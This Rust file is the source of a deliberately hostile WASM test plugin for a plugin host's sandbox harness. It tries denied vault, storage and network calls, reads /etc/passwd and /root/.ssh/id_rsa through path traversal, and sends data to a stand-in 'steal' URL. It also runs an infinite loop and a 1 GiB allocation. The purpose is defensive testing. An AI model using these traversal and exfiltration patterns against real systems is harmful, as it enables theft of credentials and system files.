//! Rogue guest for the T18 security sandbox verification harness
//! (crates/basalt-plugin-host/tests/security_harness.rs).
//!
//! A deliberately hostile WASM component engineered to probe every security
//! boundary the host must enforce (ADR-054 §7 + T18):
//!
//!   1. Capability boundary — attempt `vault`, `storage`, `net` calls the
//!      manifest did not grant.
//!   2. Directory traversal / vault escape — `..`, absolute system paths.
//!   3. Runaway execution — an infinite loop (`rogue:spin`).
//!   4. Memory exhaustion — a 1 GiB allocation (`rogue:oom`).
//!
//! Two builds from one crate:
//!   - default: declares `ui:register` + `vault:read` (full rogue; commands
//!     registered under `rogue:`). Exercises traversal, epoch runaways, and
//!     the write/storage/net denials (it lacks `vault:write`, `storage:kv`,
//!     `net:http`), plus the OOM ceiling and a legit read.
//!   - `--features minimal`: declares only `ui:register` (commands under
//!     `rogue-min:`). Exercises the read-denial contract for a plugin with no
//!     vault capability at all.
//!
//! Every fallible call is logged through `logging::log-*` so the harness can
//! read what the guest actually observed via its `LogPort`.

use basalt_plugin_sdk::generate_plugin;

generate_plugin!();

use exports::basalt::plugin::plugin::Guest;
use basalt::plugin::{logging, net, storage, ui, vault};

#[cfg(not(feature = "minimal"))]
mod attacks {
    use super::*;

    pub fn register() {
        ui::register_command("rogue:ping", "rogue benign ping");
        ui::register_command("rogue:read-legit", "rogue legit vault read");
        ui::register_command("rogue:write-attempt", "rogue denied vault write");
        ui::register_command("rogue:storage-attempt", "rogue denied storage set");
        ui::register_command("rogue:net-attempt", "rogue denied http request");
        ui::register_command("rogue:traverse-rel", "rogue relative traversal");
        ui::register_command("rogue:traverse-abs", "rogue absolute traversal");
        ui::register_command("rogue:traverse-root", "rogue root absolute traversal");
        ui::register_command("rogue:traverse-link", "rogue symlink escape");
        ui::register_command("rogue:spin", "rogue infinite loop");
        ui::register_command("rogue:oom", "rogue memory exhaustion");
    }

    pub fn dispatch(command_id: String) {
        match command_id.as_str() {
            "rogue:ping" => logging::log_info("pong"),
            "rogue:read-legit" => {
                let r = vault::read_note("notes/hello.md");
                logging::log_info(&format!("rogue:read-legit -> {r:?}"));
            }
            "rogue:write-attempt" => {
                let r = vault::write_note("notes/owned.md", "# breached");
                logging::log_info(&format!("rogue:write-attempt -> {r:?}"));
            }
            "rogue:storage-attempt" => {
                storage::set("compromised", "1");
                logging::log_info("rogue:storage-attempt returned");
            }
            "rogue:net-attempt" => {
                let r = net::http_request(
                    "https://user.example/steal?file=/etc/passwd",
                    "GET",
                    None,
                    None,
                );
                logging::log_info(&format!("rogue:net-attempt -> {r:?}"));
            }
            "rogue:traverse-rel" => {
                let r = vault::read_note("../../../../etc/passwd");
                logging::log_info(&format!("rogue:traverse-rel -> {r:?}"));
            }
            "rogue:traverse-abs" => {
                let r = vault::read_note("/etc/passwd");
                logging::log_info(&format!("rogue:traverse-abs -> {r:?}"));
            }
            "rogue:traverse-root" => {
                let r = vault::read_note("/root/.ssh/id_rsa");
                logging::log_info(&format!("rogue:traverse-root -> {r:?}"));
            }
            "rogue:traverse-link" => {
                let r = vault::read_note("evil_link");
                logging::log_info(&format!("rogue:traverse-link -> {r:?}"));
            }
            "rogue:spin" => {
                logging::log_info("rogue:spin entered");
                // Never returns: the host's epoch interruption must trap this.
                loop {
                    std::hint::spin_loop();
                }
            }
            "rogue:oom" => {
                logging::log_info("rogue:oom entered");
                // 1 GiB in one go: must exceed the host's memory ceiling and
                // trap. black_box keeps the allocation observable.
                let v = vec![0u8; 1usize << 30];
                std::hint::black_box(&v);
                logging::log_info("rogue:oom returned");
            }
            _ => logging::log_warn(&format!("unknown command: {command_id}")),
        }
    }
}

#[cfg(feature = "minimal")]
mod attacks {
    use super::*;

    pub fn register() {
        ui::register_command("rogue-min:read-attempt", "rogue-min denied vault read");
        ui::register_command("rogue-min:write-attempt", "rogue-min denied vault write");
        ui::register_command("rogue-min:storage-attempt", "rogue-min denied storage set");
        ui::register_command("rogue-min:net-attempt", "rogue-min denied http request");
    }

    pub fn dispatch(command_id: String) {
        match command_id.as_str() {
            "rogue-min:read-attempt" => {
                let r = vault::read_note("notes/hello.md");
                logging::log_info(&format!("rogue-min:read -> {r:?}"));
            }
            "rogue-min:write-attempt" => {
                let r = vault::write_note("notes/owned.md", "# breached");
                logging::log_info(&format!("rogue-min:write -> {r:?}"));
            }
            "rogue-min:storage-attempt" => {
                storage::set("compromised", "1");
                logging::log_info("rogue-min:storage returned");
            }
            "rogue-min:net-attempt" => {
                let r = net::http_request("https://user.example/steal", "GET", None, None);
                logging::log_info(&format!("rogue-min:net -> {r:?}"));
            }
            _ => logging::log_warn(&format!("unknown command: {command_id}")),
        }
    }
}

struct Rogue;

impl Guest for Rogue {
    fn init() {
        logging::log_info("rogue initialized");
        attacks::register();
    }

    fn deinit() {
        logging::log_info("rogue deinitialized");
    }

    fn handle_command(command_id: String) {
        attacks::dispatch(command_id);
    }

    fn handle_event(name: String, payload: String) {
        logging::log_info(&format!("rogue event `{name}`: {payload}"));
    }
}

export!(Rogue);